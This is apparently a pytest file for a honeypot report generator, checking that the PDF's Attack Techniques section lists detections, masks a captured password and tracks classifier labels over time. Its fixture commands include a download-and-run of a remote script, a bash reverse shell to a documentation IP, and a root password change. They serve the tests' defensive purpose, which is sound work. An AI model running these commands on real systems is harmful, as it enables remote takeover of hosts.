"""D-427: the PDF report's Attack Techniques section (cdp-detect-v1 on the raw commands; command numbers only)."""
import json

from ai_core.reports import pdf, report_doc
from ai_core.reports.service import REPORT_VERSION, report_id_for
from tests.phase17_helpers import make_event, mini_world, service

CMDS = ["uname -a", "wget http://198.51.100.7/x.sh", "chmod +x x.sh", "./x.sh",
        "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", "echo 'root:Zq9Secret' | chpasswd", "frobnicate --now"]


def world(tmp_path, cmds):
    ev = [make_event("t0", "cowrie.session.connect", "2026-12-02T09:00:00.000000Z", dst_port=2222, protocol="ssh"),
          make_event("t0", "cowrie.login.success", "2026-12-02T09:00:01.000000Z", username="root", password="pw")]
    ev += [make_event("t0", "cowrie.command.input", f"2026-12-02T09:00:{2 + i:02d}.000000Z", input=c) for i, c in enumerate(cmds)]
    ev.append(make_event("t0", "cowrie.session.closed", "2026-12-02T09:01:00.000000Z", duration=60))
    conn = mini_world(tmp_path, ev)
    return conn, service(conn, tmp_path / "r", now=lambda: "2026-12-03T00:00:00.000000Z")


def pdf_text(tmp_path) -> str:
    return " ".join(pdf.extract_text((tmp_path / "r" / f"{report_id_for('t0')}.pdf").read_bytes()).split())


def test_content_carries_detections_and_intent_without_command_text(tmp_path):
    _, s = world(tmp_path, CMDS)
    c = s.content("t0", "x")
    rules = [d["rule_id"] for d in c["detections"]["detections"]]
    assert {"DET-DIS-001", "DET-EXE-001", "DET-EXE-004", "DET-EXE-003", "DET-OTH-001", "DET-PER-004"} <= set(rules)
    assert c["detections"]["unexplained_commands"] == [7]
    assert {r["label"] for r in c["intent"]} >= {"Other", "Persistence"}
    blob = json.dumps(c["detections"]) + json.dumps(c["intent"])
    assert "Zq9Secret" not in blob and "198.51.100.7" not in blob     # numbers only; the password is detected, not copied


def test_the_pdf_has_the_section_with_techniques_sources_and_unexplained_commands(tmp_path):
    _, s = world(tmp_path, CMDS)
    s.generate("t0")
    text = pdf_text(tmp_path)
    assert REPORT_VERSION == "cdp-report-v5" and "Attack Techniques" in text
    assert "T1059.004 Unix Shell: reverse shell" in text and "critical" in text
    assert "#5 bash -i >& /dev/tcp/198.51.100.7/4444 0>&1" in text            # D-428: the command itself, not only its number
    assert "#6 echo 'root:[redacted]' | chpasswd" in text                      # masked exactly as in the commands table
    assert "Hybrid result: labels by source" in text and "technique rules only" in text
    assert "Commands no rule explains: #7." in text
    assert "Zq9Secret" not in text and "cdp-detect-v1@sha256:" in text
    assert text.index("What the Classifier Said") < text.index("Attack Techniques") < text.index("Containment")


def test_a_session_without_commands_says_so(tmp_path):
    _, s = world(tmp_path, [])
    s.generate("t0")
    assert "No technique rule matched a command of this session." in pdf_text(tmp_path)


def test_content_built_before_v4_still_renders_without_the_section(tmp_path):
    _, s = world(tmp_path, CMDS)
    c = s.content("t0", "x")
    del c["detections"], c["intent"]
    doc = report_doc.build(c)
    assert doc.blocks and all(title != "Attack Techniques" for _, _, title, _ in doc.toc)
    assert "detection_note" in report_doc.TEXT and any(t.startswith("Techniques.") for t, _ in report_doc.TEXT["limits"])


def test_v5_shows_the_classification_over_time_with_both_sides(tmp_path):
    """D-428: every classification step, the classifier's labels next to what the technique rules found on the same
    non-empty commands; unchanged steps are one row."""
    conn, s = world(tmp_path, ["uname -a", "", "whoami", "history -c"])
    for n, (trigger, labels, at) in enumerate([("display", ["Discovery"], "09:00:03"), ("display", ["Discovery"], "09:00:05"),
                                               ("close", ["Defense Evasion", "Discovery"], "09:01:00")], 1):
        conn.execute("INSERT INTO predictions (classification_id, session_id, command_count, trigger, method, status, "
                     "predicted_labels, result_json, created_at) VALUES (?,?,?,?,?,?,?,?,?)",
                     (f"c{n}", "t0", n, trigger, "distilbert", "ok", json.dumps(labels), "{}", f"2026-12-02T{at}.000000Z"))
    conn.commit()
    c = s.content("t0", "x")
    assert [h["rule_labels"] for h in c["classification_history"]] == [["Discovery"], ["Discovery"],
                                                                         ["Defense Evasion", "Discovery"]]
    assert c["classification"]["rule_labels"] == ["Defense Evasion", "Discovery"]
    assert report_doc.step_rows(c["classification_history"]) == [
        ("1 to 2 commands", "live update", "Discovery", "Discovery"),
        ("3 commands", "session closed", "Defense Evasion, Discovery", "Defense Evasion, Discovery")]
    s.generate("t0")
    text = pdf_text(tmp_path)
    assert "Classification over time" in text and "1 to 2 commands" in text and "Technique rules, same commands" in text
    assert "the technique rules found Defense Evasion, Discovery" in text
    assert text.index("Hybrid result") < text.index("Classification over time") < text.rindex("Attack Techniques")


def test_technique_commands_are_shortened_and_counted():
    cmds = [{"n": i, "text": t} for i, t in enumerate(["a", "b " * 40, "c", "d"], 1)]
    out = report_doc.technique_commands([1, 2, 3, 4], cmds)
    assert out.startswith("#1 a; #2 b b") and "...; #3 c; and 1 more" in out
    assert report_doc.technique_commands([401], cmds) == "#401"                 # beyond the listed commands: number only
